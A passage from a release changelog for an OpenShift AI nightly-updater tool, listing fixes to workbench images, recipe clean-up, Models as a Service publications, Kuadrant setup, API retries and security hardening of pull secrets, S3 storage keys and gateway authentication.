  Workloads tab). The tab, its link, the Overview, the recipe form and Clean
  up now say so.
- **A new workbench no longer gets a deprecated image.** RHOAI 3.7 marks
  most workbench images deprecated (the dashboard labels them Deprecated:
  they get no new versions), including Jupyter Minimal, whose tag still
  carries RHOAI's `default-image` mark, so the Workbench tab and a recipe
  set workbenches up on it. Set up now picks RHOAI's own images that are not
  deprecated first (on 3.7 Jupyter | CPU, the first in the dashboard's image
  list), then custom images (an admin's custom image is not known to work as
  a workbench), and a deprecated one only when no current image is ready:
  the Workbench tab labels it Deprecated, and the result says why. RHOAI 3.6
  keeps Jupyter Minimal. A workbench already set up keeps its image; the tab
  labels it Deprecated when its image is, as the dashboard's table does.
- **A recipe's Clean up offers to turn the DataScienceCluster's `kueue`
  back.** Clean up what the recipe set up kept a component only while it
  read `Managed`, so `kueue`, which a run turns on as `Unmanaged`, was never
  offered (its Distributed workloads prerequisites step did not read as
  created either). The recipe's offer, the Environment tabs' offer and Clean
  up itself now make one check: the component is in its own on state and
  this tool's field manager still owns it. Set up now gives each time it
  turns a component on its own ID in its record; a run keeps the ID its step
  turned on and claims only that one, and its Clean up names it, checked
  again under the cluster lock right before the component goes back. So a
  component turned back and turned on again (from the Environment tab, by
  another run, even in the same second, or while the dialog was open) is not
  turned back for an old run ("turned on again since you reviewed this Clean
  up"). Runs and records from before the ID match as before; such a
  component is named `none` in the request and is not turned back once its
  record entry has an ID, and a recipe's Clean up turns back no component it
  does not name. The dialog says
  that Kueue goes back last, only once no ClusterQueue or LocalQueue is left
  on the cluster, and sends only the components it says go back: one it
  lists as staying on is not turned back by the server either. KServe is
  listed as staying on for a model the Environment status shows in a project
  that stays, not because the recipe has a model (one that failed or was
  deleted no longer keeps it on). Clean up's messages
  about a component that is not turned back no longer call it `Managed`
  (`Not turned back: kueue (in use: ...)`, `... so it stays Unmanaged`).
- **The recipe's Clean up dialog names RHOAI 3.6's components.** It listed
  `aiHub` and `ogx` by their keys; they now read AI hub and OGX. AI hub stays
  on while the model registry stays, as `modelregistry` does (Clean up keeps
  it while a registry is left), and turning it back says that it also
  removes the Model Catalog, as the Environment page's Clean up does.
- **The API client retries when the API server asks it to.** Right after
  Connectivity Link was installed, Set up's wait for Kuadrant's API stopped
  after 21 seconds on `429 TooManyRequests: storage is (re)initializing`, the
  API server's answer while a new CRD's watch cache initializes, and said the
  API "is not served after 10:00". The client now retries as client-go does: a
  429 or 5xx that carries `Retry-After` in seconds is sent again after that
  many seconds, at most 10 times (a 5xx only for a read: a write may have been
  applied), and the waits of one request add up to at most 32 seconds (the
  largest wait the API server asks for). Versioned RHOAI reads and Diagnostics
  still take a conversion failure, which never clears, at once. The check
  whether Kuadrant's API is served lists with `limit=1`, which the API server
  serves from etcd while the new CRD's watch cache initializes, and the waits
  for Kuadrant's and CloudNativePG's APIs treat a 429 that outlasts the
  retries as "not served yet" and poll on. A wait that another read error
  ends now says `Stopped waiting for ... after <m:ss>: <error>` instead of
  claiming the whole timeout. Errors of a throttled request carry errorCode
  `rate_limited`. See [RUNBOOK §11.10](RUNBOOK.md#1110-the-api-server-asks-to-retry-429-retry-after).

- **A fresh Connectivity Link install no longer leaves Kuadrant stuck
  without Authorino and Limitador.** Set up (the MaaS tab, and models'
  prerequisites through a gateway) created the Kuadrant CR as soon as its API
  was served. For up to 30 seconds after a CRD is Established, the API server
  refuses objects owned by its CRs with `blockOwnerDeletion` (its admission
  RESTMapper is reset every 30 seconds), so Kuadrant's operator failed to
  create Authorino and Limitador. It retries such errors, but can drop its
  own retry (Kuadrant/kuadrant-operator#2102), and Kuadrant then stays not
  Ready ("limitador resource not in topology") until its operator restarts.
  Set up now waits until 45 seconds after CRD `kuadrants.kuadrant.io` turned
  Established, by the API server's clock, before it creates the CR (no wait
  for an older CRD; a CRD not Established yet is read again for up to 30
  seconds), and stops without creating it when the CRD cannot be read or does
  not turn Established. When Kuadrant is not Ready after 5 minutes and has
  not made Authorino, Set up stops there instead of going on to the database
  and the gateway and waiting for Authorino as long again. Its message, and
  the Authorino TLS step's (also when the operation ends while it waits),
  gives what the wait found (not the wait's own deadline) and quotes
  Kuadrant's Ready condition; when Kuadrant reports Authorino or Limitador
  missing from its topology, it says that a cluster-admin can restart
  Kuadrant's operator (`oc rollout restart
  deployment/kuadrant-operator-controller-manager -n <namespace>`); the tool
  restarts nothing itself. No new permission: the CRD is read from the
  cluster-wide CRD list, by name, which the tool already reads.

- **Workbenches start on ROSA HCP.** A workbench pulls its image through the
  internal registry (`image-registry.openshift-image-registry.svc:5000/<applications namespace>/<image>:<tag>`,
  as the dashboard writes it), whose pull-through follows the image mirror to
  `quay.io/rhoai` but never sees `kube-system/additional-pull-secret`: on a
  hosted control plane that Secret reaches the nodes only. So every
  workbench, made by this tool or in the RHOAI dashboard, stayed in
  `ImagePullBackOff`. On ROSA HCP the tool now also writes Secret
  `rhoai-nightly-updater-pull` (only an exact `quay.io/rhoai` entry, never a
  generic `quay.io` login; labelled as the tool's) into RHOAI's applications
  namespace, which it reads from the DSCInitialization: when the pull secret
  is saved, and after Update (also under Argo CD), Reinstall, Refresh,
  creating the DataScienceCluster and setting up a workbench (a fresh cluster
  has no applications namespace when the pull secret is saved). The
  **Pull secret** item says whether the internal registry can pull nightly
  images and offers **Copy for the internal registry** and **Remove the
  internal registry's copy**. A Secret of that name the tool did not create
  is never changed or removed. Self-managed clusters are unchanged (their
  registry uses `openshift-config/pull-secret`); the gitops profile reads no
  Secret, so it documents an `oc` command instead
  ([GITOPS](docs/GITOPS.md#workbench-images-on-rosa-hcp)).

- **A recipe's playground works when its model is offered only through
  Models as a Service.** Publishing the model through MaaS (or reaching it
  through MaaS) takes it out of the dashboard's Gen AI assets, so the
  playground offers it only as a Models as a Service model, and the
  Playground step stopped with "has no ready chat model". The step now sets
  the playground up with that model's Models as a Service entry (found from
  its MaaSModelRef), and fails with the reason when it is missing or not
  ready; a ready playground of this tool counts as done, since the
  playground offers each user's Models as a Service models per request.
  The recipe form and the review say so. The Playground tab's
  set-up confirmation names models by their display names, and the tab says
  which models Set up chose (the tool now records them) and that the
  playground offers the project's own ready models and the Models as a
  Service models each user's subscriptions allow.

- **The Ray samples' head no longer runs out of memory.** In the 5.0.0
  pre-releases the samples' head and worker had 1 CPU and 2 GiB (requests
  equal to limits), and the head was OOMKilled seconds after it started. They
  now use the CodeFlare SDK's defaults (above), and the ClusterQueue quota
  grows from 6 CPUs / 11 GiB to 6 CPUs / 19 GiB to hold them. Set up keeps
  what is there, so the Distributed workloads tab now shows the live
  ClusterQueue's quota and flags a queue or sample an earlier version made
  with other sizes, and a recipe no longer counts those as set up: Clean
  up, then Set up.

- **Deleting a pipeline server no longer breaks the workbenches that use its
  dashboard Connection.** A workbench a user attached
  `rhoai-nightly-updater-s3` to in the dashboard kept naming it after the
  pipeline server (and with it the Connection) was deleted, and the
  workbenches webhook then refused every update of it, Stop and Start
  included. Delete, Recreate and Clean up now take the Connection off the
  workbenches that name it in `opendatahub.io/connections` first (only that
  entry; the others stay; running workbenches restart, so work not saved to
  disk is lost), after you confirm each one: the confirmation lists them, a
  workbench that started using it since (checked again right before the
  delete), or was made again under the same name, refuses the request before
  anything is deleted, and a failed change stops before anything is deleted. The
  Pipelines tab names the workbenches that use the Connection. Every change
  is tried as a dry run first, and a workbench the webhook refuses (another
  of its Connections is gone) is named with the webhook's reason.
  Workbenches that load the Connection without the annotation (attached by
  RHOAI 2.x) are listed but not changed: they fail to start after the
  deletion until you remove it from them in the dashboard. New
  permission used with your own token: `patch` on Notebooks.

- **A recipe project's Clean up deletes the project you reviewed, and a
  second confirmation no longer loses the first.** A dialog left open while
  its project was deleted and a recipe made it again deleted the new
  project; the request now carries the UID shown (`recipeProjectUIDs`,
  required), and Clean up refuses, before anything runs, a project made
  again since. A refusal to confirm a project's contents now lists all of
  them for every project that holds any, so a project whose contents were
  all confirmed is no longer refused again on the retry.

- **Recipe projects follow the cluster.** The Recipes page lists every
  project recipes created that the cluster still has (not only the last
  run's), and Clean up everything on the Environment page offers them, each
  deleted with the same guards (recorded UID, the tool's label and the
  recipe annotation, and the confirmation of what it holds that the tool did
  not create, per project). The background check forgets a recorded recipe
  project once its namespace is gone. The Recipes page reads the run every
  15 seconds while it is visible, so a run resumed elsewhere shows without a
  reload. A clean-up's result says what each part did ("Kept Managed:
  aipipelines (this tool did not turn it on).") instead of "Deleted" for what
  it kept, and the recipe Clean up no longer reads "Deleted the 0 parts".
  The clean-up request takes `recipeProjects` (a list) and
  `confirmProjectContents` per project.

- **A MaaSModelRef deleted outside this tool no longer leaves a "Partly
  published" row and a Failed subscription.** Publish routes the model
  through `maas-default-gateway` alone, so after `oc delete maasmodelref`
  the background check never took the publication for gone: the tab asked
  to Unpublish, and the subscription and access policy kept listing the
  missing reference, which MaaS marks Failed for every published model.
  The background check now takes the model out of the subscription, the
  access policy and the gateway's projects, and the record keeps only what
  restoring its routing writes back. The row, from the live model, reads
  "No MaaS reference; the model still routes through the MaaS gateway, so
  its direct address does not answer." with **Restore direct routing**,
  which puts back its gateways and Gen AI studio label with your token.
  Delete model and Clean up MaaS also work in this state.
- **A published model in a project being deleted reads "Being removed
  with its project".** For about 45 seconds the row showed "Published;
  waiting" with Unpublish and Change limit, because the background check
  empties the record within a second and the row then followed the
  MaaSModelRef that is deleted with the project. The row now follows the
  project (or the model) being deleted, whatever the record says.
- **A deleted project this tool added to the inference gateway reads as
  this tool's.** When the project's namespace UID was recorded and the
  project had been deleted, the Models tab said "this tool did not add
  it". It now says the next Models change removes it, as it does; a
  project made again under the name (another UID) is still not the tool's
  entry. The other line now reads "this tool has no record that it added
  it".
- **The Environment page reads its status one request at a time.** After
  quick polling had stopped at 10 minutes, a later change that started
  settling again ran the quick polling beside the 45-second re-read, so two
  status requests could run at once, and the page said at once that it had
  stopped checking. One poller now does both: each settling period polls
  quickly again for its own 10 minutes, and a read still running is waited
  for.
- **Clean up confirms only the pipeline servers you ticked.** A refresh
  while the Clean up dialog was open could turn a ticked pipeline server
  into one this tool has no record of, and the dialog then sent it as
  confirmed by you. The dialog now unticks such a server, and a
  confirmation names the server's UID: Delete, Recreate and Clean up skip
  the record check only for that server, so one deleted and made again
  since is refused.
- **An Unpublish that failed on the model's Gen AI studio label is
  finished by Unpublish again.** When Unpublish routed the model back but
  could not put back its `opendatahub.io/genai-asset` label and
  `opendatahub.io/genai-use-case` annotation, the background check took the
  publication for gone and dropped what Unpublish had to put back, so the
  model stayed out of Gen AI studio's AI assets. The publication now stays
  while the tool's model still lacks them: the row reads Partly published
  and offers Unpublish, which puts them back.
- **The MaaS tab shows what is on the cluster, not this tool's record.**
  A project deleted while its model was published left a "Needs attention:
  Partly published ... this tool's record of the publication still in
  place. Unpublish to finish removing it" row, built from the record alone,
  and the Unpublish dialog said the model keeps running. Such a publication
  now has no row: the tab names it as being removed automatically (the
  background check removes what is left) and shows a problem only when
  that removal failed, with its error. A project being deleted shows its
  model as being removed, with no buttons. A publication only the record
  still lists is "Not published" (Publish is offered), and the Models
  tab's teardown no longer refuses such a model.
- **Gone MaaS publications are removed within seconds of opening the
  tab.** A MaaS status read that finds a publication whose project or model
  is gone starts the background check at once instead of waiting up to
  five minutes: in the background (the read does not wait), under the same
  cluster lock and cross-pod lease, at most one per minute, and never in
  the gitops profile.
- **A deleted MaaS project no longer keeps MaaS from being turned off.**
  The Components page's MaaS guard counted the publications in this tool's
  record, so one whose project was gone still blocked removing
  `aigateway.modelsAsAService`. It now counts the MaaSModelRefs on the
  cluster (anyone's) and this tool's platform setup only.
- **The MaaS gateway admits only projects with a publication on the
  cluster.** Set up, Publish, Unpublish and the background check wrote
  `maas-default-gateway`'s list of projects from this tool's record, so a
  publication only the record still listed kept (or put back) its project
  on the gateway, whose editors could then attach routes to it. The list
  is now the projects of this tool's MaaSModelRefs on the cluster.
- **The MaaS tab's DataScienceCluster part is this tool's only while it
  owns the field.** It said "set up by this tool" from the record alone,
  also after someone else set `modelsAsAService` or `aigateway`. As for the
  prerequisites, the part (and the platform) now counts as this tool's
  only while the record says it changed the field and its field manager
  still owns it.
- **A MaaS publication belongs to the model it published.** Publish now
  records the model's UID with the gateways and Gen AI metadata Unpublish
  writes back. A model deleted and made again under its name, also by this
  tool, is not the published one: its old publication is removed
  automatically, and the old values are never written to the new model.
- **The records forget projects that are gone.** The background check
  (at start and every five minutes) now also drops the entries of the
  models, pipeline server and playground records whose project no longer
  exists; they only piled up. An entry is kept while its project exists, is
  being deleted or cannot be read, and a model's while its MaaS publication
  is still recorded.
- **The nodes' pull secret card says what it knows.** "Entry set by: This
  tool" came from this tool's record alone: the updater may not read
  `openshift-config/pull-secret` (SECURITY.md). The card now says the entry
  is recorded as added by this tool and that Add and Remove check it with
  your permissions before they change anything.
- **A MaaS publication of which nothing is left is dropped.** When the
  project and model are still there but the MaaSModelRef is gone and the
  model no longer routes through the MaaS gateway (the reference deleted
  outside this tool, or a publish that stopped before it), the publication
  stayed in this tool's record for good. It is now named as being removed
  and the background check drops it (and its subscription entry); the
  model's row is "Not published".
- **"Through MaaS only" belongs to the model that was published.** The
  Models tab's "Through MaaS only" and the unpublish step of its Delete
  came from the MaaS record by name, so a model made again under the name
  before the background check ran inherited them. They now count only for
  the model whose UID the publication recorded.
- **Delete model names a MaaSModelRef someone else made.** It said
  "Unpublish it on the MaaS tab first", but the MaaS tab leaves such a
  reference alone and offers no Unpublish. Delete still refuses (the
  reference would point at nothing), and now says the reference is not
  this tool's and whoever made it removes it.
- **A pipeline server this tool has no record of is deleted only when you
  confirm it.** Delete and Clean up took a pipeline server with this tool's
  label as the tool's, although a project editor can set that label (or
  make the server again under its name). One whose UID this tool did not
  record (set up before 3.0.1, or labelled by someone else) is now deleted
  only when you confirm it: the Delete and Recreate dialogs say so, and
  Clean up lists it unticked with the reason. The server refuses without
  the confirmation, and also while it cannot read its record.
- **This tool's pipeline servers and models in a project that is no longer
  a Data Science project are shown.** Once the RHOAI dashboard's label was
  removed from a project, the project picker dropped it, and this tool's
  pipeline server and models there vanished from the page while still
  using the S3 storage and the inference gateway; Clean up then called the
  pipeline server one "this tool did not create". The Pipelines and Models
  tabs now name them ("no longer a data science project") with Delete, and
  Clean up offers them as this tool's.
- **The Environment page follows the cluster on its own.** Once nothing
  was starting or being deleted, the page never read the cluster again
  until you clicked Refresh, so something deleted elsewhere kept its row and
  its Delete and Clean up buttons. The status, MaaS and the prerequisites
  are now read again every 45 seconds while the browser tab is visible
  (never while it is hidden, at once when you come back, one read at a
  time), and opening Clean up reads the status again before it lists what
  goes.
- **A deleted project on the inference gateway's list is no longer a
  warning.** The Models tab showed it as "deleted — Remove" in a warning
  that asked you to confirm its removal. A project this tool added is
  already taken off the list at the next Models change or Clean up; the
  tab now says so on a plain line ("Project X no longer exists; it is
  removed from the gateway at the next Models change", or that this tool
  did not add it), with a Remove that runs at once, with your sign-in.
- **A playground made later is not taken for this tool's.** When this
  tool's record of a playground had no server UID yet (the install never
  confirmed one), any playground created after the request counted as the
  tool's, so one someone made in that project days later was offered to
  Clean up. That rule now holds only within the install's own window (its
  retries and its wait, 9 minutes); past it the playground is not this
  tool's and the next playground operation drops the record.
- **A project made again is not the one this tool added to the inference
  gateway.** The record of the projects this tool added to the gateway's
  list held names only, so a project deleted and created again under the
  name (and put on the list by someone else) counted as the tool's: the
  Delete dialog said deleting the last model takes it off the list, and the
  teardown did. The record now keeps each project's namespace UID; a
  project with another UID is not the tool's entry, is never taken off by
  it, and is dropped from the record. Entries recorded by earlier versions
  keep their name-only meaning.
- **Delete S3 storage is offered for what is on the cluster.** After a
  deletion that did not finish, Delete stayed offered because this browser
  remembered the failure: in another browser it was gone, and here it
  stayed even with nothing left. The status now names this tool's storage
  objects a deletion left (its Secret, Service and NetworkPolicy, besides
  the data volume and the Route), and Delete is offered while they are
  there.
- **A DataScienceCluster change applies only to the DSC it was checked
  on.** The Components page's changes (a component's state, Fix, soft
  reset) and Diagnostics' disable-component fix tested only the fields
  they change, so a DSC deleted and created again with the same name, or
  changed elsewhere after the removal checks ran, was still patched. The
  JSON Patch now also tests the DSC's uid and resourceVersion (the read
  every check was made on). The operator's status writes move the
  resourceVersion too, so when the patch finds the DSC changed (nothing
  was changed), the DSC is read again and the whole change is checked
  again on that read (the removal preconditions, and for a reviewed change
  its plan) before the next patch, at most 3 patches and only on the same
  DSC (uid); a check that now fails stops it, and a read that fails says
  that nothing was changed. This was the unmerged October fix for the
  disable-component fix, carried over to the rework. The API server
  answers a failed `test` with a bare 422 ("the server rejected our
  request due to an error in our request", no cause; kube-apiserver
  `applyJSPatch`), so the tool reads the DSC again after a 422 to tell
  them apart: a moved resourceVersion is checked again as above, an
  unchanged one is the API server's own refusal (a validation rule, the
  operator's webhook), shown as before. Diagnostics' stored field types
  fix now tells a changed object from a refusal the same way (it
  reported a changed object as "The API server refused the change"),
  and the hard reset says the DSC was deleted or created again instead
  of "refused the release default" when the uid test of its dry run
  fails.

- **IPv6 clusters.** The API server address was built as
  `https://<KUBERNETES_SERVICE_HOST>:<port>`, which is not a valid URL when
  the host is an IPv6 address (IPv6 or IPv6-primary dual-stack clusters),
  so every call failed. The address is now bracketed (`https://[fd02::1]:443`),
  as client-go does.

- **Update under Argo CD refuses when it cannot read OLM's progress.** The
  check that keeps Update from deleting a Subscription OLM is still
  installing took a Subscription or InstallPlan it could not parse for
  "nothing pending". It now refuses with "Nothing was changed".

- **A component that serves a CRD conversion webhook can be set to
  Removed again when that CRD holds no objects.** Setting
  `mcplifecycleoperator` (or any component whose Service converts a CRD)
  to Removed was always refused with "This tool cannot list those objects": the check
  was written when every read used the ServiceAccount, which may not read
  arbitrary kinds. Since 4.0.0 the plan and the change carry the signed-in
  cluster-admin's own token, so the check now lists each such CRD's objects
  in every namespace with that token, at the CRD's storage version, one
  page of 20. With none, this check no longer blocks (the other removal
  checks still run). With some, the refusal says how many ("4", or "20 or
  more" when the API server has more), names up to five
  (`namespace/name`) and gives the `oc delete` command; the removal stays
  refused until none remain. A list that fails (403, a conversion error, a
  timeout) or a request without the user's sign-in still refuses, with the
  error and the `oc get <crd> -A` command. Only a list of the CRD's objects
  is taken for "none": an answer from the API server that is not one (no
  `items`, `items: null`, or another kind than the CRD's own list kind,
  such as a `Status`) refuses the same way, since every Kubernetes list
  carries `items`. The Components page's repair
  preview (`GET /api/components`, admin-only) now also carries the
  signed-in cluster-admin's own client in the full profile, as the plan
  does, so it runs the same check and no longer blocks a "Reset to
  defaults" or "Remove extra components" repair that removes such a
  component while its CRD holds no objects. The gitops profile never acts
  with the user's token, so its preview still refuses. The ServiceAccount
  gains no permission
  ([RUNBOOK §11.9](RUNBOOK.md#119-change-or-reset-the-datasciencecluster)).
- **A failed DataScienceCluster repair names the real reason.** Every error
  of `POST /api/components/dsc/repair` was answered 422 `validation`: a
  DataScienceCluster that changed since it was read (the API server's 409),
  an ended sign-in (401), a refusal by the user's RBAC (403) and an
  unreachable API all read as "validation". They are now 409 `conflict`,
  401 `session_expired`, 403 `forbidden` and 502 `network` (or the status
  of the API server's answer); the repair's own refusals ("refresh and
  review again") stay 422 `validation`. The other changes whose errors were
  a bare 500 `internal` with no reason (MLflow, pipeline servers, the S3
  storage, Dashboard Dev, the pull secret, the node pull check, assist
  rollout, Diagnostics fixes, the update dry run, creating the
  DataScienceCluster) answer the same way, and five reads (activity,
  Diagnostics, Environment status, the pull secret test, node
  verification) answer with the status and errorCode of their error. The
  UI titles a 409 `conflict` "The object changed in the meantime", not
  "Cluster busy".
- **An operation that crashes on a bug ends cleanly.** A panic in one of
  the 13 streamed operations (update, install, refresh, the DSC hard reset,
  node setup, storage migration, models, MaaS, the playground, MLflow
  samples, prerequisites, clean up) was logged without its stack, the
  stream ended without a final event (the UI waited, then fell back to
  polling) and the user's 30-second slot stayed taken; the update dry run
  answered an empty 200. Every stream now runs through one helper that
  logs the panic with its stack, ends the stream with a failed result
  ("stopped on an internal error ... check what it changed"), and gives
  the slot back; the dry run answers 500 `internal`.
- **Dashboard Dev no longer reports the dashboard ready with one of its
  pods missing.** With `spec.replicas: 2` and only one pod (the second not
  created, for example refused by a quota), the dashboard state said
  ready and not rolling out. Fewer pods than the Deployment asks for is now
  "Rolling out", as `kubectl rollout status` treats it.
- **An API response over 50 MiB says so.** The updater reads at most
  50 MiB of one API server response; a larger one came back cut and
  failed later as "unexpected end of JSON input". It is now an error that
  names the request and the limit. The Quay token response is read with a
  1 MiB bound like every other external read, and the three admin reads
  (DSC plan, S3 credentials, MaaS groups) check the user's permission once
  per request instead of twice.
- **An operation whose lease renewals fail stops 10 s before another pod
  may take over.** The holder judged its renewals only when one returned,
  and counted from when the last successful write returned, not from the
  heartbeat time written into the lease (which other pods compare with
  the 45 s TTL). Depending on how long the writes took, it kept running
  until 5 s, 2 s or 0 s before the lease expired instead of 10 s before
  it. It now stops 35 s after that heartbeat, between renewals or during
  one.
- **A page that cannot load after the updater was updated keeps the
  masthead and offers Reload.** A tab opened before an update of the
  updater asks for the old version's files of a page it has not opened
  yet, and they are gone: the whole app, masthead and navigation included,
  was replaced by "Something went wrong: Loading chunk N failed" until a
  reload. That page now says "This page could not be loaded" with
  **Reload**, under the masthead and navigation, and going to another page
  clears it; any other error still shows the app-wide message
  ([RUNBOOK §3](RUNBOOK.md#3-app-down-or-pod-not-starting)).
- **Polls stop when your session ends, and an older answer no longer
  replaces a newer one.** After the OpenShift session expired, the app
  kept asking for the operation, the status and the Dashboard Dev state
  every few seconds, for answers that could only be a sign-in page; it now
  stops polling until you sign in again. A slower, older answer could
  replace a newer one on the MaaS tab, a project's playground and MLflow
  samples, and in Diagnostics when a fix's rescan overtook the scan; the
  newest request's answer now wins. Leaving a page cancels its reads,
  which ran on for up to the client's 120 s timeout. While the Dashboard
  Dev page is open, the app takes the dashboard state from it instead of
  reading it a second time.
- Pages no longer render again on every poll whose answer did not
  change: a page that reads none of the polled state rendered again every
  15 s while idle and every 3 s while an operation ran.

### Security

- Go 1.27.5 (CI, the image build and the GitHub workflows): fixes the
  standard-library advisories GO-2026-7038 (encoding/json), GO-2026-7049 and
  GO-2026-7051 (net/http) and GO-2026-7052 (net/http HTTP/2) that govulncheck
  reports with 1.27.4.
- **Model setup takes a model off a gateway that does not check tokens.**
  When a model set up through a gateway also answered a request without a
  token, setup failed but left it reachable by anyone. Setup now asks again
  for up to a minute (a refusal in that time is a pass: the gateway's
  authentication was still being set up); if nothing refused and
  the last answer it saw was a 2xx (calls with no answer do not clear it),
  setup removes the route from the model it just applied, so the model answers
  only inside the cluster, and says what a further request without a token
  got. The model, its token and the project's place on the gateway stay;
  the operation still fails, and the message says to fix the gateway's
  AuthPolicy and set the model up again. A model replaced meanwhile is not
  changed. The Check and the status only report it and point to Set up
  again inside the cluster.
- **A user's reads no longer show what the ServiceAccount read.** Every
  read client of a user who is not a cluster-admin is now marked as theirs,
  as their project actions are. So the Environment status of their project
  no longer names the cluster's image mirror (its name and registries) or a
  new node while a model's pull waits for a mirror. The model registry
  status reports a failed read of this tool's record by its HTTP status
  only.
- **The playground's Set up shows a project user no ServiceAccount error
  text.** When this tool's records cannot be read, the ownership check
  gives only the HTTP status. The hint to re-apply the template
  (`make upgrade`) is shown to cluster-admins only.
- **Gateway authentication counts as ready only while it runs.**
  Connectivity Link's CSV must have Succeeded (or Kuadrant's controller
  must have an available replica), and its Kuadrant CR must be Ready, as
  the MaaS status reads them. Until then, a model set up through a gateway
  is refused with the reason to wait. A model reached inside the cluster
  keeps its token authentication.
- **The project S3 storage's fence check fails closed.** A NetworkPolicy
  `nightly-s3-ingress` that cannot be read now says that the fence is not
  verified. The storage then needs attention instead of reading as Ready.
- **The shared S3 storage's fence is never hidden by another repair
  reason.** NetworkPolicy `seaweedfs-ingress` is the only control in front
  of SeaweedFS's unauthenticated IAM gRPC port, but its check ran only when
  no other repair reason was set, so a different image or the old
  admin-password layout hid a missing or widened fence. It now comes first
  (the others become warnings), and a policy that cannot be read says the
  fence is not verified instead of nothing.
- **"Secured" S3 storage is this tool's record, not the IAM flags.** Flags
  added by hand left the old admin key working while the S3 tab said it no
  longer works, and Secure S3 storage skipped the key rotation. The claim
  now needs the pod template's `rhoai-nightly-updater/secured-admin-key`,
  which only the rotating flows write (Repair keeps it only where it was);
  the flags alone stay a capability. Storage with the flags but no record
  (a 5.0.0 pre-release's, or flags set by hand) still gives new pipeline
  servers keys of their own and looks each server's key up live; it shows
  "Admin key rotation not recorded" instead of claiming the old key stopped
  working, and Secure S3 storage rotates the admin key and records it.
- **Observability Clean up puts MaaS's user IDs setting back.** It removed
  the usage logs but left `captureUser: true` that this tool set, so a
  later usage-logs Set up recorded user names without a new opt-in. Clean
  up now restores the recorded value (only while it is this tool's) and
  stops before its record goes when the tenant cannot be read.
- **MaaS readiness claims only what is observed.** Authorino TLS is ready
  only once its Deployment mounts the certificate and has rolled out, and
  an unreadable Authorino now blocks Publish (fail closed); the gateway's
  authentication counts as enforced only when every managed AuthPolicy is
  Enforced at its current generation; the Kuadrant CR read is the oldest not
  being deleted, as Kuadrant chooses; Kuadrant without a Connectivity Link
  CSV needs an available controller replica; Keycloak Set up and status say
  the gateway takes the realm only once Kuadrant enforces it.
- **This tool's MaaS subscription no longer outranks other
  subscriptions.** maas-api binds a key minted without naming a
  subscription to the caller's subscription with the highest priority, and
  every signed-in user is in this tool's (`system:authenticated`). Earlier
  versions gave it priority 10 while it was the only subscription, so
  subscriptions an admin created later at the default 0 lost to it; and
  "one below the lowest" gave negative values, which maas-api reads as 0.
  The claims in 3.0.0 and later that such a key "never goes to it" were
  wrong. Every write of the subscription (Publish, Change limit, Change
  who can use them, Unpublish of one of several models, the background
  prune) now sets priority 0, the CRD's default and the lowest MaaS
  honours: a subscription at 1 or more wins. On a tie at 0 MaaS decides:
  it takes the one whose largest single token limit on any of its models is larger (the time window is not compared; Unlimited counts as largest), then the first by name
  (the MaaS tab names the subscriptions at 0; MaaS marks them
  `SpecPriorityDuplicate` in their status, which is expected). Naming the
  subscription when creating a key avoids the choice. A subscription with
  another priority shows a warning on the MaaS tab with **Set to the
  lowest priority (0)**, which changes only its `spec.priority`. Keys
  already bound to it keep it: revoke them and make them again. No RBAC
  change.
- On ROSA HCP the `quay.io/rhoai` token is also copied into RHOAI's
  applications namespace (Secret `rhoai-nightly-updater-pull`), with the
  signed-in cluster-admin's token; only cluster-admins and OpenShift's own
  accounts may read Secrets there. The ServiceAccount gains nothing
  ([SECURITY.md](SECURITY.md#the-internal-registrys-copy-of-the-pull-secret-rosa-hcp-500)).
- The app now receives the `user:full` token of every RHOAI user who signs
  in, not only cluster-admins'; it uses a non-admin's token only for their
  own reads.
- The ServiceAccount gains no permission and loses three: `get` on the
  MLflow samples' names, on ConfigMap `gen-ai-aa-custom-model-endpoints` and
  on InferenceServices.
- The MLflow samples status was cached per project for every user; caches
  of reads made with a user's token are now keyed by that token.
- **A SeaweedFS key of its own for each pipeline server.** The S3 storage's
  admin key no longer goes into pipeline projects. A first setup runs
  SeaweedFS with IAM writes on and self-service off; each pipeline server
  the tool records gets user `rnu-dspa-<project>` (list, read, write and
  delete in bucket `pipelines`), and its key, checked against the storage
  first, goes into `nightly-dspa-s3` and the dashboard Connection. Deleting
  the pipeline server deletes the user. Migrate storage ends in the same
  state. Storage an earlier version set up shows **Not secured** (S3
  storage tab, Pipelines tab, Overview) with **Secure S3 storage**: a new
  admin key and a key per recorded pipeline server, never run on its own;
  until then a new pipeline server is not set up. Restart workbenches and
  model deployments that use the Connection afterwards. Any project's key
  still reaches every project's artifacts in the bucket (SECURITY.md).
  `make test-seaweedfs-podman` checks it against the pinned SeaweedFS image.
  Keys of pipeline servers that no longer exist show as **Leftover keys**,
  removed with **Remove leftover keys** after a confirmation that lists
  them. The first Set up or Repair with this version restarts SeaweedFS once
  (its pod template gets a checksum of the admin keys). No RBAC change.

### Known issues

- **Qwen3.5 on an older CPU preset image.** Qwen3.5 needs a vLLM CPU image of
  Red Hat AI Inference 3.5.0 or later. Choosing an older CPU preset image (or
  a `VLLM_CPU_IMAGE` that old) makes the model restart over and over; use the
  newest released Red Hat image instead (**Use the newest released Red Hat
  image** when setting it up again).
- **Some stopped hard resets cannot be finished, only dismissed.** A reset
  of 5.0.0-alpha.4 or earlier that stopped after its create has no create
  id, so **Finish the hard reset** refuses its DataScienceCluster; and
  Finish refuses for good once the installed CSV or the CRD's storage
  version changed since the reset. **Dismiss this hard reset** forgets the
  record; the marks it had not put back stay missing (Clean up treats those
  fields as set by someone else).

## [4.0.1] - 2026-11-25

Same template as 4.0.0 (revision 7): upgrade with the release's
`install.sh` ([UPGRADING.md](docs/UPGRADING.md#patch-and-minor-releases)),
no full redeploy.

### Fixed

- **Server-side dry runs of a delete deleted.** Five checks asked for a
  server-side dry run in the URL (`?dryRun=All`) while sending
  DeleteOptions (UID preconditions) in the body, and the API server then
  reads only the body's options (k8s.io/apiserver
  `pkg/endpoints/handlers/delete.go:95-128`, v0.35+; `:95-126` in v0.32
  and v0.33), so each "dry run" was a real delete. What that did in
  released versions:
  - **Removing the image mirror (4.0.0):** opening the review of **Remove
    the image mirror** (Status page; self-managed, ROSA Classic and OSD
    clusters only) deleted ImageDigestMirrorSet `rhoai-quay-mirror` at
    once, also when you then clicked Cancel. The Machine Config Operator
    then took the mirror off the nodes, draining each node first, one at a
    time by default (a single-node cluster is not drained). Where another
    ImageDigestMirrorSet or ImageContentSourcePolicy still redirects
    `registry.redhat.io/rhoai` to `quay.io/rhoai`, the nodes kept that
    mirror and normally nothing rolled out. Confirming then said "Nothing
    to change" and wrote no activity entry. If you opened that review and
    still want the mirror, set it up again with **Create the image
    mirror**; without a mirror, nightly installs and updates fail.
